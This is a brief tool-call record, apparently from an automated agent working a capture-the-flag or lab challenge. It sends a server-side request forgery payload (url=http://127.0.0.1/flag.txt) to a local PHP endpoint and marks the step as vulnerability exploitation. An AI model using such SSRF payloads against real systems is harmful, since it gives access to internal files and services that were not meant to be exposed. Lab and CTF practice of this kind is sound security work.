# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含flag内容或端口限制提示","directly_call_identifier":"ssrf_flag_txt_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1/flag.txt","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"identifier":"ssrf_flag_txt_test","next_movements":[{"id":"vuln_exploit","op":"doing"}]}
```

